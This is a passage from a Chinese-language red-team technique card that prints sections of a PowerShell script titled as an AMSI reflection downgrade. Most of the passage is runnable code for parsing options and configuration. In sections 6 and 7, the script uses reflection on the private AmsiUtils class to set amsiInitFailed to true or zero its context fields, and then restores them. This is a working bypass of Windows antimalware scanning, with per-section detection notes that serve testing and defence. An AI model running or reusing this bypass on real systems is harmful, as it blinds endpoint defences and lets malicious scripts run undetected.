            $Inline = $Token.Substring($Eq + 1)
        }
        # 去掉前缀的 -/-- 以及内部连字符，使 -PatchField、--patch-field 等价。
        $Key = $Name.TrimStart('-').Replace('-', '').ToLowerInvariant()
        # 归一化后匹配：大小写、单/双前缀与内部连字符均不影响选项身份。
        switch ($Key) {
            # 开关型选项不接受内联值，带值会掩盖后续参数错误，故直接按 E_ARG 拒绝。
            'help' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'help takes no value' }
                $Opts.Help = $true
            }
            'h' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'help takes no value' }
                $Opts.Help = $true
            }
            'selftest' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'selftest takes no value' }
                $Opts.Selftest = $true
            }
            # 取值型选项优先用内联值，否则读取下一参数；缺值与空串均归 E_ARG。
            { $_ -in @('config', 'loglevel', 'patchfield') } {
                $Value = $Inline
                # 未使用 = 传值时向前看一项，避免越界访问 $Argv 并区分缺值。
                if ($null -eq $Value) {
                    if ($i + 1 -ge $Argv.Count) { Stop-Cskf 1 'E_ARG' "missing value for $Name" }
                    $Value = [string]$Argv[++$i]
                }
                # 空值不视为有效配置，防止把空字符串当作显式来源覆盖下层配置。
                if ($Value -eq '') { Stop-Cskf 1 'E_ARG' "empty value for $Name" }
                # 按归一化键写回对应选项，取值合法性（白名单、枚举）留待主流程校验。
                switch ($Key) {
                    'config'     { $Opts.Config = $Value }
                    'loglevel'   { $Opts.LogLevel = $Value }
                    'patchfield' { $Opts.PatchField = $Value }
                }
            }
            # 未落入任何分支的参数一律拒绝，不静默忽略，避免拼写错误被误当作默认行为。
            default { Stop-Cskf 1 'E_ARG' "unknown option: $Name" }
        }
    }
    # 返回选项对象供主流程按 D02 优先级合并；解析阶段不做任何反射或文件访问。
    return $Opts
}
```
条件：见卡头前提；本段另需参数以 `-X`、`--X` 或 `-X=值` 形式传入，且不含位置参数。
检测/噪声：无独立行为，随主流程（主流程状态初始化、配置解析与运行前提预检）触发；参数解析本身不产生系统事件，失败仅输出 `run.fail` 日志与退出码 1。

### 4. JSON 配置读取、四层配置合并与帮助输出

本段包含 `Load-JsonConfig`、`Resolve-ConfigValue` 与 `Show-Usage`：先按 1 MiB 上限、UTF-8 无 BOM、严格 UTF-8 解码、JSON 语法与顶层对象约束读取配置，再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 脚本内置默认值」逐项合并并回传来源，`-Help` 则只打印用法。显式配置不存在退出 1，读取被拒退出 4，内容违规退出 3，类型不符退出 3；未知字段只计数告警，不打印名称与值。

```powershell
# AMSI反射降级.ps1 第 4/7 段：JSON 配置读取、四层配置合并与帮助输出
# ---------------- JSON 配置读取（D02 四层优先级中的第三层） ----------------
# Load-JsonConfig：读取并校验可选 JSON 配置，返回含 Present/Unknown/LogLevel/PatchField 的对象。
# 输入 Path 为配置路径、Explicit 表示是否由命令行显式指定；默认路径不存在返回 Present=$false。
# 失败分支：显式路径不存在 1/E_ARG，读取被拒 4/E_PERM，其他读取或内容违规 3/E_JSON，字段类型不符 3/E_VERIFY。
function Load-JsonConfig([string]$Path, [bool]$Explicit) {
    # -LiteralPath 防止路径中的通配符被展开；-PathType Leaf 排除目录。
    if (-not (Test-Path -LiteralPath $Path -PathType Leaf)) {
        # 区分显式与默认路径：显式传入不存在的文件是参数错误，默认配置缺失则跳过第三层。
        if ($Explicit) { Stop-Cskf 1 'E_ARG' 'explicit config file not found' }
        return [PSCustomObject]@{ Present = $false; Unknown = 0; LogLevel = $null; PatchField = $null }
    }
    # 先解析为绝对路径再读取，避免相对路径受后续工作目录变化影响。
    $FullPath = (Resolve-Path -LiteralPath $Path).ProviderPath
    # 一次性读入全部字节，便于随后统一执行大小上限、BOM 与严格 UTF-8 校验。
    try {
        $Bytes = [System.IO.File]::ReadAllBytes($FullPath)
    # 权限拒绝单独归 4/E_PERM，其他读取失败归 3/E_JSON，避免把磁盘错误误判为权限问题。
    } catch [System.UnauthorizedAccessException] {
        Stop-Cskf 4 'E_PERM' 'config file access denied'
    } catch {
        Stop-Cskf 3 'E_JSON' 'config file read failed'
    }
    # 空文件与超过 1 MiB 均按 D02 配置约束拒绝，防止异常大文件消耗内存。
    if ($Bytes.Length -eq 0) { Stop-Cskf 3 'E_JSON' 'empty config file' }
    if ($Bytes.Length -gt $MaxConfigBytes) { Stop-Cskf 3 'E_JSON' 'config file exceeds 1 MiB' }
    # D02 要求 JSON UTF-8 无 BOM。
    # 检查前三字节是否为 EF BB BF：D02 要求 JSON 为 UTF-8 无 BOM，ConvertFrom-Json 不会自行拒绝。
    if ($Bytes.Length -ge 3 -and $Bytes[0] -eq 0xEF -and $Bytes[1] -eq 0xBB -and $Bytes[2] -eq 0xBF) {
        Stop-Cskf 3 'E_JSON' 'UTF-8 BOM not allowed'
    }
    # 第二参数 true 启用严格解码回退，任何非法 UTF-8 字节序列都会触发 DecoderFallbackException。
    $StrictUtf8 = [System.Text.UTF8Encoding]::new($false, $true)
    try {
        $Text = $StrictUtf8.GetString($Bytes)
    } catch [System.Text.DecoderFallbackException] {
        Stop-Cskf 3 'E_JSON' 'config file is not valid UTF-8'
    }
    # -ErrorAction Stop 将解析错误转为终止错误，由 catch 统一映射为 3/E_JSON。
    try {
        $Obj = ConvertFrom-Json -InputObject $Text -ErrorAction Stop
    } catch {
        Stop-Cskf 3 'E_JSON' 'config file is not valid JSON'
    }
    # ConvertFrom-Json 对 [] 返回数组，对基本类型返回标量，均非顶层对象。
    # 5.1 的 ConvertFrom-Json 对数组或标量返回非 PSCustomObject，顶层对象约束在此收口。
    if (-not ($Obj -is [System.Management.Automation.PSCustomObject])) {
        Stop-Cskf 3 'E_JSON' 'top-level JSON value is not an object'
    }
    # 仅 log_level 与 patch_field 进入白名单，其余键按计数告警，避免日志泄露未知字段名与值。
    $KnownKeys = @('log_level', 'patch_field')
    $Props = @($Obj.PSObject.Properties)
    $Unknown = 0
    # 第一遍只统计未知字段数量；5.1 不拒绝重复键，需操作者手工保证配置无重复键。
    foreach ($P in $Props) {
        if ($P.Name -notin $KnownKeys) { $Unknown++ }  # 未知字段只计数，不打印名称与值
    }
    $LogLevelVal = $null
    $PatchFieldVal = $null
    # 第二遍提取已知字段并校验其 CLR 类型必须是 [string]；非字符串归 3/E_VERIFY，不打印字段值。
    foreach ($P in $Props) {
        if ($P.Name -eq 'log_level') {
            if (-not ($P.Value -is [string])) { Stop-Cskf 3 'E_VERIFY' 'log_level must be a string' }
            $LogLevelVal = $P.Value
        } elseif ($P.Name -eq 'patch_field') {
            if (-not ($P.Value -is [string])) { Stop-Cskf 3 'E_VERIFY' 'patch_field must be a string' }
            $PatchFieldVal = $P.Value
        }
    }
    # 返回结构化结果供主流程执行四层合并，Present 标记文件层是否实际生效。
    return [PSCustomObject]@{
        Present    = $true
        Unknown    = $Unknown
        LogLevel   = $LogLevelVal
        PatchField = $PatchFieldVal
    }
}

# 按 D02 优先级合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 脚本内置默认值。
# Resolve-ConfigValue：按 D02 优先级「命令行 > CSKF_* 环境变量 > JSON 字段 > 脚本默认值」择一取值。
# 输入 Cli/EnvName/JsonVal/Default；返回含 Value 与 Source（cli/env/json/default）的对象，Source 供 config.loaded 溯源。
# 本函数无失败分支；空串按「未提供」处理，不覆盖下层配置。
function Resolve-ConfigValue([string]$Cli, [string]$EnvName, [string]$JsonVal, [string]$Default) {
    # 非空命令行值优先级最高，直接锁定来源，不再读取环境变量或 JSON。
    if ($null -ne $Cli -and $Cli -ne '') { return [PSCustomObject]@{ Value = $Cli; Source = 'cli' } }
    # 按名称读取环境变量；空串视为未设置，不覆盖下层配置。
    $EnvVal = [Environment]::GetEnvironmentVariable($EnvName)
    if ($null -ne $EnvVal -and $EnvVal -ne '') { return [PSCustomObject]@{ Value = $EnvVal; Source = 'env' } }
    # JSON 字段非空时作为第三层生效，否则回退到脚本内置默认值。
    if ($null -ne $JsonVal -and $JsonVal -ne '') { return [PSCustomObject]@{ Value = $JsonVal; Source = 'json' } }
    return [PSCustomObject]@{ Value = $Default; Source = 'default' }
}

# Show-Usage：响应 -Help 向 stdout 打印参数、环境变量、优先级与退出码说明，无输入、无返回值。
# 仅输出帮助文本，不写 JSON Lines、不读取配置或接触 AmsiUtils；调用方随后直接退出 0。
function Show-Usage {
    # 首行标出脚本名、清单行号与靶场边界，避免帮助文本被误用于非授权环境。
    [Console]::Out.WriteLine('AMSI反射降级.ps1 (R-C2X-30) - 仅限自有隔离靶场当前会话')
    [Console]::Out.WriteLine('用法:')
    [Console]::Out.WriteLine('  -PatchField <FIELD>  目标字段名，默认 amsiInitFailed（兼容 --patch-field）')
    [Console]::Out.WriteLine('  -Config <FILE>       JSON 配置文件，默认 ./cskf.json（兼容 --config）')
    [Console]::Out.WriteLine('  -LogLevel <LEVEL>    DEBUG|INFO|WARN|ERROR，默认 INFO（兼容 --log-level）')
    [Console]::Out.WriteLine('  -Selftest            只读模式：只检查字段是否存在，不修改任何值')
    [Console]::Out.WriteLine('  -Help                显示本帮助并退出 0')
    [Console]::Out.WriteLine('环境变量: CSKF_PATCH_FIELD, CSKF_CONFIG, CSKF_LOG_LEVEL')
    [Console]::Out.WriteLine('优先级: 命令行 > CSKF_* > JSON 字段 > 脚本内置默认值')
    [Console]::Out.WriteLine('退出码: 0 成功 | 1 参数/未找到 | 2 内部错误 | 3 校验失败 | 4 权限不足')
}
```
条件：见卡头前提；本段另需 `<CONFIG_FILE>` 为 ≤1 MiB、UTF-8 无 BOM、顶层为对象的 JSON；显式指定但文件不存在退出 1，读取被拒退出 4，内容不合规退出 3；5.1 的 `ConvertFrom-Json` 不拒绝重复键，需操作者手工保证。
检测/噪声：读取环境变量与配置文件属于本机文件访问，可被文件审计或 EDR 文件读取遥测记录；未知字段只记一次 `config.unknown` 计数 WARN，不输出字段名与字段值；`-Help` 分支不读取配置、不接触 `AmsiUtils`。

### 5. 主流程状态初始化、配置解析与运行前提预检

本段初始化 `finally` 恢复所需共享状态，处理 `-Help` 与四层配置合并，校验 `<PATCH_FIELD>` 标识符/白名单和 `<LOG_LEVEL>` 枚举，随后执行 PSEdition `Desktop` 与 5.1 版本预检、7.x 字段名拒绝以及 `FullLanguage` 语言模式预检。任何预检失败都在调用 `GetType`/`GetField` 之前以 `E_ARG`/`E_VERSION`/`E_PERM` 中止，不绕过 ConstrainedLanguage。

```powershell
# AMSI反射降级.ps1 第 5/7 段：主流程状态初始化、配置解析与运行前提预检
# 主流程共享状态：FinalCode/FinalShort 记录最终退出码与短码，FieldInfo/OriginalValue/HasOriginal/Modified
# 供 finally 恢复使用，FieldName/FieldVersion 记录白名单解析结果，Sw 统计全流程耗时；
# 各类失败统一经 Stop-Cskf 抛出，由 catch/finally 收口，不绕过原值恢复。
# ---------------- 主流程 ----------------
    # 初始退出码为 0/E_OK；try 未抛异常时 finally 后直接以此退出。
$FinalCode = 0
$FinalShort = 'E_OK'
    # FieldInfo 与 OriginalValue 仅在字段定位、读值成功后才有意义，供 finally 判空。
$FieldInfo = $null
$OriginalValue = $null
    # HasOriginal 与 Modified 分别守卫「原值已保存」与「SetValue 已成功」，避免误恢复或漏恢复。
$HasOriginal = $false
$Modified = $false
$FieldName = ''
$FieldVersion = ''
    # 秒表在状态变量初始化后启动，覆盖配置解析、反射读写与恢复的耗时。
$Sw = [System.Diagnostics.Stopwatch]::StartNew()

    # 统一 try/catch/finally：任何 Stop-Cskf 或未预期异常都先经 catch 分类，再经 finally 恢复。
try {
    # 命令行解析最先执行，-Help 与语法错误在进入配置读取之前即分流。
    $Cli = Parse-CliArgs $args
        # -Help 路径只打印用法并记 help 日志，不加载配置、不接触任何反射成员。
    if ($Cli.Help) {
        Show-Usage
        Write-CskfLog 'INFO' 'help' 0 'usage printed'
        exit 0
    }

    # 配置文件入口本身也按命令行 > 环境变量 > 默认值解析，仅命令行来源视为显式。
    # 第三层配置：配置文件入口本身也按命令行 > 环境变量 > 默认值解析。
    # 此处 JsonVal 传 $null，因为 JSON 内部不含自身路径字段。
    $ConfigRes = Resolve-ConfigValue $Cli.Config 'CSKF_CONFIG' $null $DefaultConfig
    $ExplicitConfig = ($ConfigRes.Source -eq 'cli')
    $Cfg = Load-JsonConfig $ConfigRes.Value $ExplicitConfig
    # 未知字段只记一次 WARN 计数，不输出字段名与字段值，防止泄露配置内容。
    if ($Cfg.Unknown -gt 0) {
        Write-CskfLog 'WARN' 'config.unknown' 0 ('config: ' + $Cfg.Unknown + ' unknown field(s) ignored')
    }

    # 目标字段与日志级别各自按四层优先级合并，Source 用于记录实际生效层。
    $PatchRes = Resolve-ConfigValue $Cli.PatchField 'CSKF_PATCH_FIELD' $Cfg.PatchField $DefaultPatchField
    $LevelRes = Resolve-ConfigValue $Cli.LogLevel 'CSKF_LOG_LEVEL' $Cfg.LogLevel $DefaultLogLevel
    $FieldName = $PatchRes.Value
    $LogLevel = $LevelRes.Value

    # 标识符正则先拦住非法字符，白名单再区分 5.1 与 7.x 字段；不通过则按 1/E_ARG 退出。
    # 参数校验：<PATCH_FIELD> 只接受标识符字符且在白名单内；<LOG_LEVEL> 只接受枚举。
    if ($FieldName -notmatch '^[A-Za-z_][A-Za-z0-9_]*$') {
        Stop-Cskf 1 'E_ARG' 'invalid patch_field identifier'
    }
    if (-not $KnownFields.ContainsKey($FieldName)) {
        Stop-Cskf 1 'E_ARG' 'patch_field is not in the known field list'
    }
    if ($LogLevel -notin $AllowedLogLevels) {
        Stop-Cskf 1 'E_ARG' 'log_level must be DEBUG, INFO, WARN or ERROR'
    }
    # 级别校验通过后更新全局阈值，后续 field.found、run.end 等 DEBUG 事件才按新级别过滤。
    $CurrentLevelNumber = Get-LevelNumber $LogLevel
    $FieldVersion = $KnownFields[$FieldName]

    # config.loaded 仅记录各字段来源与 selftest 标记，不输出配置原文或环境变量值。
    Write-CskfLog 'INFO' 'config.loaded' 0 ('config loaded: patch_field=' + $FieldName +
        '(' + $PatchRes.Source + ') log_level=' + $LogLevel + '(' + $LevelRes.Source + ')' +
        ' config=' + $ConfigRes.Source + ' selftest=' + $Cli.Selftest)

    # PSEdition 缺失时按 Desktop 处理；非 Desktop 或非 5.1 一律 3/E_VERSION，不执行任何反射。
    # 版本预检：5.1 专有字段名/行为；PSEdition Core 与 7.x 名称一律拒绝。
    # 用 ContainsKey 兼容旧版 5.1 构建中可能不存在 PSEdition 键的 $PSVersionTable。
    $Edition = if ($PSVersionTable.ContainsKey('PSEdition')) { [string]$PSVersionTable.PSEdition } else { 'Desktop' }
    $Ver = [version]$PSVersionTable.PSVersion
    if ($Edition -ne 'Desktop' -or $Ver.Major -ne 5 -or $Ver.Minor -ne 1) {
        Stop-Cskf 3 'E_VERSION' ('requires Windows PowerShell 5.1, got ' + $Edition + ' ' + $Ver.ToString())
    }
    # 7.x 的 s_ 前缀字段已被白名单识别，此处直接以 3/E_VERSION 拒绝，不调用 GetValue/SetValue。
    if ($FieldVersion -ne '5.1') {
        Stop-Cskf 3 'E_VERSION' ('patch_field ' + $FieldName + ' belongs to PowerShell 7.x, not 5.1')
    }

    # 仅 FullLanguage 允许反射；ConstrainedLanguage/RestrictedLanguage/NoLanguage 均按 4/E_PERM 停止。
    # 语言模式预检：CLM 下任意反射成员访问受策略限制，不尝试绕过。
    # 语言模式由会话策略决定，本脚本只做安全边界守卫，不尝试绕过 CLM。
    $LanguageMode = [string]$ExecutionContext.SessionState.LanguageMode
    if ($LanguageMode -ne 'FullLanguage') {
        Stop-Cskf 4 'E_PERM' ('reflection requires FullLanguage, got ' + $LanguageMode)
    }
```
条件：见卡头前提；本段另需 `$PSVersionTable.PSEdition` 为 `Desktop` 且版本恰为 5.1、`<PATCH_FIELD>` 属于 5.1 白名单、`$ExecutionContext.SessionState.LanguageMode` 为 `FullLanguage`，否则分别在预检处退出 3、3、4。
检测/噪声：本段产生 `help`、`config.unknown`（WARN）、`config.loaded` 与预检失败时的 `run.fail` 自产日志；预检拒绝时不接触 `AmsiUtils`，进程启动的命令行可见 Security 4688/Sysmon 1，具体事件见「对应检测观测」。

### 6. 类型与字段解析、只读自检、置位与读回核对

本段经 `[Ref].Assembly.GetType($TypeFullName)` 与 `GetField($FieldName, NonPublic|Static)` 定位目标字段，核对 `FieldType` 后按 `-Selftest` 分流只读退出；正式路径先保存原值，再按 `*InitFailed` 置 `$true` 或 IntPtr 字段清零执行 `SetValue` 并读回核对。`-Selftest` 与字段已达标路径不写值；类型/字段缺失、类型不符、读值或写入被拦截分别归 1/3/4，`$Modified` 仅在写入成功后置位以驱动恢复。

```powershell
# AMSI反射降级.ps1 第 6/7 段：类型与字段解析、只读自检、置位与读回核对
    # [Ref].Assembly 指向 System.Management.Automation.dll；GetType/GetField 找不到时返回 $null 而非抛异常。
    # 取类型与字段：GetType/GetField 找不到时返回 $null 而不抛异常，必须显式判空。
    # GetType 只取得 Type 对象，不触发静态构造；首次 GetValue/SetValue 才触发 AmsiUtils 初始化。
    $AmsiUtilsType = [Ref].Assembly.GetType($TypeFullName)
    if ($null -eq $AmsiUtilsType) {
        Stop-Cskf 1 'E_NOT_FOUND' ('type not found: ' + $TypeFullName)
    }
    # 必须显式传 NonPublic|Static（0x28），默认 Public|Instance|Static 必然找不到私有静态字段。
    $FieldInfo = $AmsiUtilsType.GetField($FieldName, $BindFlags)
    if ($null -eq $FieldInfo) {
        Stop-Cskf 1 'E_NOT_FOUND' ('field not found with NonPublic|Static (0x28): ' + $FieldName)
    }
    # FieldType 核对是防止跨构建语义漂移的最后一道校验，不匹配按 3/E_VERIFY 拒绝且不写值。
    if ($FieldInfo.FieldType -ne $ExpectedFieldTypes[$FieldName]) {
        Stop-Cskf 3 'E_VERIFY' ('field type mismatch: ' + $FieldName + ' is ' + $FieldInfo.FieldType.FullName)
    }
    # field.found 为 DEBUG 级，仅在 <LOG_LEVEL> 为 DEBUG 时输出；flags=0x28 便于区分标志位遗漏。
    Write-CskfLog 'DEBUG' 'field.found' 0 ('field resolved: ' + $TypeFullName + '.' + $FieldName +
        ' type=' + $FieldInfo.FieldType.Name + ' flags=0x28 mode=' + $LanguageMode)

    # 只读自检在字段定位后即退出，不调用 GetValue/SetValue，也不改变任何进程状态。
    # -Selftest 只读模式：只检查类型与字段是否存在、类型是否匹配，绝不调用 GetValue/SetValue。
    if ($Cli.Selftest) {
    # selftest.ok 附带字段类型、标志与语言模式，并携带耗时，用于只读排查字段缺失或命名差异。
        Write-CskfLog 'INFO' 'selftest.ok' 0 ('selftest ok: ' + $TypeFullName + '.' + $FieldName +
            ' exists, type=' + $FieldInfo.FieldType.Name + ' flags=0x28 mode=' + $LanguageMode),
            '', [int]$Sw.ElapsedMilliseconds
        exit 0
    }

    # 先保存原值并设置 HasOriginal，确保后续任何写入失败都能在 finally 中恢复。
    # 置位前检查：先保存原值，再判断是否需要写入；读值会触发 AmsiUtils 静态构造。
    # GetValue($null) 读取静态字段会触发 AmsiUtils 静态构造；读值异常统一归 4/E_PERM。
    try {
        $OriginalValue = $FieldInfo.GetValue($null)
        $HasOriginal = $true
    } catch {
        Stop-Cskf 4 'E_PERM' ('reading field failed: ' + $_.Exception.GetType().Name)
    }
    # 仅生成供日志使用的脱敏前态文本，不输出指针数值。
    $Before = Format-FieldValue $OriginalValue $FieldInfo.FieldType

    # 按字段名后缀选择目标值：InitFailed 置 $true 走 InitFail 短路，其余 IntPtr 字段清零触发重新初始化。
    if ($FieldName -like '*InitFailed') {
        # 置位 amsiInitFailed 使 ScanContent 短路并返回 AMSI_RESULT_NOT_DETECTED(1)，不改写 amsi.dll 代码页。
        # bool 标志置 true：使 ScanContent 走 InitFail 短路，返回 AMSI_RESULT_NOT_DETECTED。
        $TargetValue = $true
    } else {
        # 刻意不构造伪造非零指针，避免 amsi.dll 解引用无效 HAMSICONTEXT/HAMSISESSION 导致访问冲突。
        # IntPtr 上下文/会话只清空为零，触发下次检查重新初始化；不伪造非零指针。
        $TargetValue = [IntPtr]::Zero
    }
    # 目标态同样脱敏为 True 或 zero，仅用于比对与日志，不参与实际写入。
    $Target = Format-FieldValue $TargetValue $FieldInfo.FieldType

    # 原值已等于目标态时不写入，直接输出 state.already 退出 0，避免无意义的反射写与日志噪声。
    if ($OriginalValue -eq $TargetValue) {
        Write-CskfLog 'INFO' 'state.already' 0 ('field already in target state: ' + $FieldName +
            '=' + $Before + '; no write performed'), '', [int]$Sw.ElapsedMilliseconds
        exit 0
    }

    # $Modified 只在 SetValue 成功后置位，使 finally 精确区分「已改写需恢复」与「未写入」。
    # 执行置位并读回核对；$Modified 置位后 finally 一定尝试恢复原值。
    # 权限/只读/策略类异常统一归 4/E_PERM，其余意外异常归 2/E_INTERNAL。
    try {
        $FieldInfo.SetValue($null, $TargetValue)
        $Modified = $true
        # UnauthorizedAccessException 表示访问检查拒绝，归 4/E_PERM。
    } catch [System.UnauthorizedAccessException] {
        Stop-Cskf 4 'E_PERM' ('SetValue denied by access check: ' + $_.Exception.GetType().Name)
        # FieldAccessException 常见于 readonly 字段或 CLM 限制，归 4/E_PERM。
    } catch [System.FieldAccessException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked on field access (readonly or CLM): ' + $_.Exception.GetType().Name)
        # MethodInvocationException 是 PowerShell 包装 .NET 反射失败的常见形式，归 4/E_PERM。
    } catch [System.Management.Automation.MethodInvocationException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked by runtime policy: ' + $_.Exception.GetType().Name)
        # VerificationException 表示验证策略拦截反射写入，归 4/E_PERM。
    } catch [System.VerificationException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked by verification policy: ' + $_.Exception.GetType().Name)
        # 其他未预期异常按内部错误记 2/E_INTERNAL，仍由 finally 尝试恢复。
    } catch {
        Stop-Cskf 2 'E_INTERNAL' ('SetValue failed: ' + $_.Exception.GetType().Name)
    }

    # 读回核对写入是否真正生效；脱敏文本只用于失败日志，避免泄露指针值。
    $AfterValue = $FieldInfo.GetValue($null)
    $After = Format-FieldValue $AfterValue $FieldInfo.FieldType
    # 读回不一致说明目标构建语义异常或被外部干预，按 3/E_VERIFY 中止并触发 finally 恢复。
    if ($AfterValue -ne $TargetValue) {
        Stop-Cskf 3 'E_VERIFY' ('readback mismatch after SetValue: expected ' + $Target + ', got ' + $After)
    }
```
条件：见卡头前提；本段另需 `AmsiUtils` 类型与 `<PATCH_FIELD>` 在 `NonPublic|Static`（0x28）下存在且 `FieldType` 与预期 `[bool]`/`[IntPtr]` 相符；正式置位还需 `SetValue` 未被 CLM 或只读字段策略拦截，不构造伪造非零指针。
检测/噪声：本段产生 `field.found`、`selftest.ok`、`state.already`、`state.set` 与失败时的 `run.fail` 自产日志；置位 `amsiInitFailed` 后，4104 `ScriptBlockText` 含 `AmsiUtils`/`NonPublic`/`Static`/`SetValue` 等文本，后续脚本块预期留下 AMSI 状态事件 `ScanContent-InitFail`（Analytic 通道需显式开启），详见「对应检测观测」。

### 7. 伴随字段摘要、异常分类与退出前恢复

本段只读采集 `amsiInitFailed`/`amsiContext`/`amsiSession` 的脱敏摘要并输出 `state.set`，随后在 `catch` 中解包 `MethodInvocationException` 并按 `CskfFailure` 归类退出码，在 `finally` 中把已改写的字段还原为 `OriginalValue` 并读回核对。恢复失败输出 `state.restore_fail` 并将无错退出码升级为 2，当前进程状态可能未还原，需结束该靶场进程。

```powershell
# AMSI反射降级.ps1 第 7/7 段：伴随字段摘要、异常分类与退出前恢复
    # 伴随字段按 5.1 的三类公共名称采集，仅用于判读初始化依赖，缺失或不可读均不影响主结果。
    # 只读采集伴随字段的摘要状态，帮助判读初始化依赖；字段缺失时跳过，不影响主结果。
    # 摘要数组仅保存「字段名=zero/nonzero/True/False/unreadable」，不记录任何指针地址。
    $Companion = @()
    # 逐个只读采集；GetValue 异常时记为 unreadable，避免单个伴随字段失败中断主流程。
    foreach ($Name in @('amsiInitFailed', 'amsiContext', 'amsiSession')) {
        try {
            # 同样使用 NonPublic|Static（0x28）定位，找不到该伴随字段时直接跳过。
            $F = $AmsiUtilsType.GetField($Name, $BindFlags)
            if ($null -ne $F) {
                # 先 GetValue 再脱敏格式化，保证日志中只有可迁移的状态描述。
                $Companion += ($Name + '=' + (Format-FieldValue ($F.GetValue($null)) $F.FieldType))
            }
        } catch {
            # 读取被拦截或抛错时保留 unreadable 占位，便于与主字段状态对照。
            $Companion += ($Name + '=unreadable')
        }
    }
    # state.set 汇总前态、后态、flags=0x28、语言模式、伴随字段摘要与耗时。
    Write-CskfLog 'INFO' 'state.set' 0 ('field set: ' + $FieldName + ' ' + $Before + '->' + $After +
        ' flags=0x28 mode=' + $LanguageMode + ' ' + ($Companion -join ' ')),
        '', [int]$Sw.ElapsedMilliseconds

    # 正常成功路径到此退出 0；finally 中 $Modified 仍为 $true，会执行恢复并记 state.restored。
    exit 0
    # 统一异常出口：解包 .NET 包装异常并按 CskfFailure 归类，最终退出码交由 finally 决定。
} catch {
    # 解包 PowerShell 调用 .NET 方法时可能产生的包装异常，再按 CskfFailure 分类。
    # 先取当前异常对象，再逐层剥离 PowerShell 调用 .NET 方法时附加的 MethodInvocationException。
    $Ex = $_.Exception
    # 仅剥 MethodInvocationException 包装，保留原始异常类型供错误分类与日志判读。
    while ($Ex -is [System.Management.Automation.MethodInvocationException] -and $null -ne $Ex.InnerException) {
        $Ex = $Ex.InnerException
    }
    # CskfFailure 携带的 Code/Short 即 Stop-Cskf 指定的 D02 退出码与短码。
    if ($Ex -is [CskfFailure]) {
        $FinalCode = $Ex.Code
        $FinalShort = $Ex.Short
    # 未归类异常按 2/E_INTERNAL 处理，仍会进入 finally 尝试恢复字段。
    } else {
        $FinalCode = 2
        $FinalShort = 'E_INTERNAL'
    }
    # run.fail 记录解包后的消息与「短码: 异常类型」，供排查字段拦截或运行时错误。
    Write-CskfLog 'ERROR' 'run.fail' $FinalCode ('failure: ' + $Ex.Message) ($FinalShort + ': ' + $Ex.GetType().Name)
    # 恢复分支：只在 SetValue 成功过且原值可用时写回原值，确保退出前不残留降级态。
} finally {
    # 恢复分支：只要 SetValue 成功过，就在脚本退出前把字段还原为原值并读回核对。
    # 三个前提同时满足才恢复：已写入、已保存原值、FieldInfo 有效；否则跳过恢复。
    if ($Modified -and $HasOriginal -and $null -ne $FieldInfo) {
        # 写回与读回核对一并放在 try 中，任何失败都记录 state.restore_fail 并升级退出码。
        try {
            # 用保存的 OriginalValue 还原，不重新计算，避免原值在置位期间被外部改写时误恢复。
            $FieldInfo.SetValue($null, $OriginalValue)
            $Restored = $FieldInfo.GetValue($null)
            # 读回不一致意味着当前进程可能仍处置位态，需记录 ERROR 并提示结束该靶场进程。
            if ($Restored -ne $OriginalValue) {
                Write-CskfLog 'ERROR' 'state.restore_fail' 2 ('restore readback mismatch: ' + $FieldName)
                # 仅在先前无错误码时覆盖为 2/E_INTERNAL，避免掩盖更具体的失败原因。
                if ($FinalCode -eq 0) { $FinalCode = 2; $FinalShort = 'E_INTERNAL' }
            } else {
            # 恢复成功才输出 state.restored，日志中的字段值经脱敏不含指针地址。
                Write-CskfLog 'INFO' 'state.restored' 0 ('field restored: ' + $FieldName + '=' +
                    (Format-FieldValue $Restored $FieldInfo.FieldType))
            }
        # 恢复写入抛异常同样按 E_INTERNAL 记录；当前进程状态可能未还原，需结束靶场进程。
        } catch {
            Write-CskfLog 'ERROR' 'state.restore_fail' 2 ('restore failed: ' + $_.Exception.GetType().Name)
            if ($FinalCode -eq 0) { $FinalCode = 2; $FinalShort = 'E_INTERNAL' }
        }
        # 无论恢复成功与否都清除 Modified，防止 finally 重复执行时再次写回。
        $Modified = $false
    }
    # run.end 为 DEBUG 级收尾事件，记录最终退出码、短码、字段名与总耗时。
    Write-CskfLog 'DEBUG' 'run.end' $FinalCode ('run end: rc=' + $FinalCode + ' ' + $FinalShort +
        ' field=' + $FieldName), '', [int]$Sw.ElapsedMilliseconds
}

# 以 FinalCode 作为进程退出码：正常/自检/已达标为 0，参数/未找到/内部/校验/权限对应 1–4。
exit $FinalCode
```
条件：见卡头前提；本段另需 `SetValue` 曾成功执行才触发恢复分支；若恢复写回抛异常或读回不一致，脚本以 2（`E_INTERNAL`）退出且当前进程字段可能仍为置位态，需结束该自建靶场 PowerShell 进程。
检测/噪声：恢复成功输出 `state.restored`，恢复失败输出 `state.restore_fail`，收尾以 DEBUG 级输出 `run.end`；伴随字段只读采集不产生独立系统事件，若置位态尚未恢复则期间后续扫描仍可能留下 `ScanContent-InitFail`（Analytic 通道需显式开启）。

## 预期行为与失败分支

正常链路：解析命令行、`CSKF_*` 环境变量与可选 JSON（按 D02 四层优先级）→ 校验 `<PATCH_FIELD>` 与 `<LOG_LEVEL>` → 版本预检（PSEdition `Desktop`、5.1）→ 语言模式预检（`FullLanguage`）→ `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` → `GetField($FieldName, NonPublic|Static)` 与 `FieldType` 校验 → 保存原值 → `SetValue` 置位 → `GetValue` 读回核对 → 只读采集伴随字段摘要并输出 `state.set` → `finally` 恢复原值、读回核对并输出 `state.restored` → 退出 0。字段已处于目标状态时输出 `state.already`、不写入、退出 0。`-Selftest` 在 `field.found` 之后输出 `selftest.ok`、不调用 `GetValue`/`SetValue`、退出 0。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 运行于 PowerShell 7+ 或非 5.1 版本 | 版本预检拒绝，不调用反射查找 | 3 | `E_VERSION`（`run.fail`） |
| `<PATCH_FIELD>` 为 7.x 的 `s_` 前缀字段名 | 白名单识别为 7.x，版本预检拒绝，不调用 `GetValue`/`SetValue` | 3 | `E_VERSION`（`run.fail`） |
